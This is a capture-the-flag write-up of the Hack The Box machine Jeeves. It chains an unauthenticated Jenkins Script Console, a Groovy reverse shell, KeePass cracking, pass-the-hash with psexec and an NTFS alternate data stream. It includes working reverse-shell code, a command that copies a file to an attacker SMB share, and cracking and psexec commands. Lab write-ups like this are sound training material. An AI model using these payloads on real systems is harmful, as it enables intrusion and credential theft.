---
title: "Jeeves - Hack The Box Writeup"
date: 2026-12-01
summary: "From an exposed Jenkins Script Console to a KeePass database, pass-the-hash, and a hidden NTFS alternate data stream."
category: "Hack The Box"
os: "Windows"
difficulty: "Medium"
tags: ["htb", "windows", "jenkins", "groovy", "keepass", "pass-the-hash", "ntfs", "ads"]
status: "retired"
draft: false
---

# Jeeves | Hack The Box

Jeeves is a medium Windows machine where the initial foothold comes from an exposed Jenkins instance. After getting a shell through its Script Console, I found a KeePass database containing credentials and an NTLM hash. That hash was the key to getting SYSTEM access, and the root flag was hidden inside an NTFS alternate data stream.

## Reconnaissance

I started with a full TCP port scan to see what was exposed.

```bash
nmap 10.129.228.112 -Pn -sV -p- -T 5
```

The scan returned four open ports:

```bash
PORT      STATE SERVICE      VERSION
80/tcp    open  http         Microsoft IIS httpd 10.0
135/tcp   open  msrpc        Microsoft Windows RPC
445/tcp   open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds
50000/tcp open  http         Jetty 9.4.z-SNAPSHOT
```

I followed that with a focused scan for default scripts and additional service information.

```bash
nmap 10.129.228.112 -Pn -sVC -p80,135,445,50000 -T 5
```

Port 80 was running IIS and showed an **Ask Jeeves** page. Port 50000 was running Jetty, but the root page returned a 404. Since Jetty was exposed on a less common HTTP port, I wanted to take a closer look at it.

### Web enumeration

I tried virtual-host enumeration against both web services using Gobuster.

```bash
gobuster vhost -u http://10.129.228.112 -w subdomains-top1million-20000.txt --append-domain -xs 400

gobuster vhost -u http://10.129.228.112:50000 -w subdomains-top1million-20000.txt --append-domain
```

Neither scan gave me anything useful, so I moved on to directory enumeration.

```bash
feroxbuster -u http://10.129.228.112 -w raft-medium-directories.txt

feroxbuster -u http://10.129.228.112:50000 -w DirBuster-2007_directory-list-2.3-medium.txt
```

The IIS scan did not reveal much beyond the site's existing files. The scan on port 50000 was more interesting:

```bash
302  /askjeeves       -> /askjeeves/
302  /askjeeves/log   -> /askjeeves/log/
200  /askjeeves/log/all
200  /askjeeves/script
```

The `/askjeeves/` path looked like the actual application, and the `/log` and `/script` endpoints were worth checking.

## Finding Jenkins

I opened `/askjeeves/log/all` first. The page was a Jenkins log, and it showed the application running from a Windows path under `C:\Users\Administrator\.jenkins`.

<figure>
  <img src="../../images/jeeves/jenkins-log.png" alt="Jenkins log showing its Windows installation path and the Jetty service" width="1402" height="381" loading="lazy" decoding="async" />
  <figcaption>The exposed Jenkins logs confirmed that Jenkins was running on Windows.</figcaption>
</figure>

Next, I visited `http://10.129.228.112:50000/askjeeves/` and landed directly on the Jenkins dashboard. I did not have to log in.

<figure>
  <img src="../../images/jeeves/jenkins-dashboard.png" alt="Jenkins dashboard accessible without authentication" width="2559" height="629" loading="lazy" decoding="async" />
  <figcaption>The Jenkins dashboard was accessible without credentials.</figcaption>
</figure>

The directory scan had already found `/askjeeves/script`. Jenkins has a Groovy Script Console that can execute code on the server. With that console exposed, I could test command execution using `whoami`.

```groovy
def cmd = "cmd.exe /c whoami".execute();
println("${cmd.text}");
```

It returned `jeeves\kohsuke`.

<figure>
  <img src="../../images/jeeves/script-console-whoami.png" alt="Jenkins Groovy Script Console executing whoami as jeeves backslash kohsuke" width="588" height="452" loading="lazy" decoding="async" />
  <figcaption>The Script Console gave me command execution as `jeeves\kohsuke`.</figcaption>
</figure>

## Getting a shell

I used it to get a reverse shell. I started a listener on my machine:

```bash
nc -nlvp 4444
```

Then I ran the following Groovy code in the Jenkins Script Console. It starts `cmd.exe`, connects back to my listener, and forwards input and output between the process and the socket.

```groovy
String host = "10.10.17.0";
int port = 4444;
String cmd = "cmd.exe";

Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s = new Socket(host, port);
InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
OutputStream po = p.getOutputStream(), so = s.getOutputStream();

while (!s.isClosed()) {
    while (pi.available() > 0) so.write(pi.read());
    while (pe.available() > 0) so.write(pe.read());
    while (si.available() > 0) po.write(si.read());
    so.flush();
    po.flush();
    Thread.sleep(50);
    try {
        p.exitValue();
        break;
    } catch (Exception e) {}
}

p.destroy();
s.close();
```

The connection came through, giving me a Windows command shell as `jeeves\kohsuke`.

<figure>
  <img src="../../images/jeeves/reverse-shell.png" alt="Netcat reverse shell connection from Jeeves showing the kohsuke account" width="925" height="375" loading="lazy" decoding="async" />
  <figcaption>Reverse shell received on port 4444.</figcaption>
</figure>

## Finding a KeePass database

While checking the user's files, I found `CEH.kdbx` in `C:\Users\Kohsuke\Documents`.

<figure>
  <img src="../../images/jeeves/keepass-file.png" alt="Windows command prompt listing CEH.kdbx in Kohsuke's Documents folder" width="752" height="325" loading="lazy" decoding="async" />
  <figcaption>The `CEH.kdbx` file in the user's Documents directory.</figcaption>
</figure>

A `.kdbx` file is an encrypted KeePass password database. If I could recover its master password, I could inspect the entries inside. I transferred it to my Kali machine to work on it locally.

On Kali, I started an SMB share:

```bash
impacket-smbserver share /home/kali/
```

From the Windows shell, I copied the database into that share:

```cmd
copy C:\Users\Kohsuke\Documents\CEH.kdbx \\10.10.17.0\share\
```

```text
1 file(s) copied.
```

### Cracking the master password

I extracted a John-compatible hash from the database and tried the `rockyou.txt` wordlist.

```bash
keepass2john CEH.kdbx > kpass.hash
john kpass.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
Loaded 1 password hash (KeePass [SHA256 AES 32/64])
Cost 1 (iteration count) is 6000 for all loaded hashes
<redacted>       (CEH)
1g ... DONE
```

John recovered the master password. I've redacted it here, along with the other credentials in this writeup.

## Reading the stored credentials

After installing the `keepassxc-full` package, I opened the database with the KeePassXC command-line tool.

```bash
keepassxc-cli open CEH.kdbx
```

After entering the master password, `ls` listed several entries, including:

```text
CEH.kdbx> ls
Walmart.com
Bank of America
It's a secret
EC-Council
Keys to the kingdom
DC Recovery PW
Jenkins admin
Backup stuff
```

At first, using `show` displayed the password field as `PROTECTED`. The `-s` option revealed the stored value, so I checked the entries that looked most relevant.

```text
CEH.kdbx> show -s "DC Recovery PW"
Title: DC Recovery PW
UserName: administrator
Password: <redacted>

CEH.kdbx> show -s "Backup stuff"
Title: Backup stuff
UserName: ?
Password: aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx:e0fb1xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

The first entry gave me an Administrator password. The second contained a pair of 32-character hexadecimal values separated by a colon, in the format `LM:NT`. That made it useful for a pass-the-hash attempt. The hashes shown above are deliberately masked and cannot be used for authentication.

## Privilege escalation with pass-the-hash

I tried the recovered Administrator password, but it did not work. The hash from **Backup stuff** was a different story.

Using Impacket's `psexec`, I authenticated as Administrator with the recovered hash pair:

```bash
impacket-psexec Administrator@10.129.228.112 \
  -hashes aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx:e0fb1xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

The command above shows the redacted hash values. In my session, the actual recovered values let `psexec` connect to the writable `ADMIN$` share, create a temporary service, and open a shell.

```text
[*] Requesting shares on 10.129.228.112.....
[*] Found writable share ADMIN$
[*] Opening SVCManager on 10.129.228.112.....
[*] Creating service ...
[*] Starting service ...

C:\Windows\system32> whoami
nt authority\system
```

I now had SYSTEM privileges on Jeeves.

## Finding the root flag in an alternate data stream

I went to `C:\Users\Administrator\Desktop` expecting to find `root.txt`, but it was not there. Instead, I found `hm.txt`.

```cmd
cd C:\Users\Administrator\Desktop
type hm.txt
```

```text
The flag is elsewhere. Look deeper.
```

That hint made me check for NTFS alternate data streams. NTFS allows a file to hold named data streams in addition to its usual contents, and `dir /r` lists them.

```cmd
dir /r
```

```text
12/24/2017  03:51 AM                36 hm.txt
                                    34 hm.txt:root.txt:$DATA
```

There it was. `root.txt` was stored as an alternate data stream attached to `hm.txt`, rather than as a separate file. I read it with:

```cmd
more < hm.txt:root.txt
```

That revealed the root flag and completed the machine.

## Final thoughts

Jeeves was a good reminder to check every exposed web service, especially ones on unusual ports. The IIS site was not where the foothold came from. The real issue was the Jenkins instance on port 50000, with its Script Console accessible without authentication.

From there, the path was straightforward once I found the KeePass database: crack the master password offline, inspect the stored entries, and use the recovered NTLM hash for pass-the-hash when the plaintext password did not work. The last twist was remembering to check alternate data streams when the root flag was missing from the Desktop.
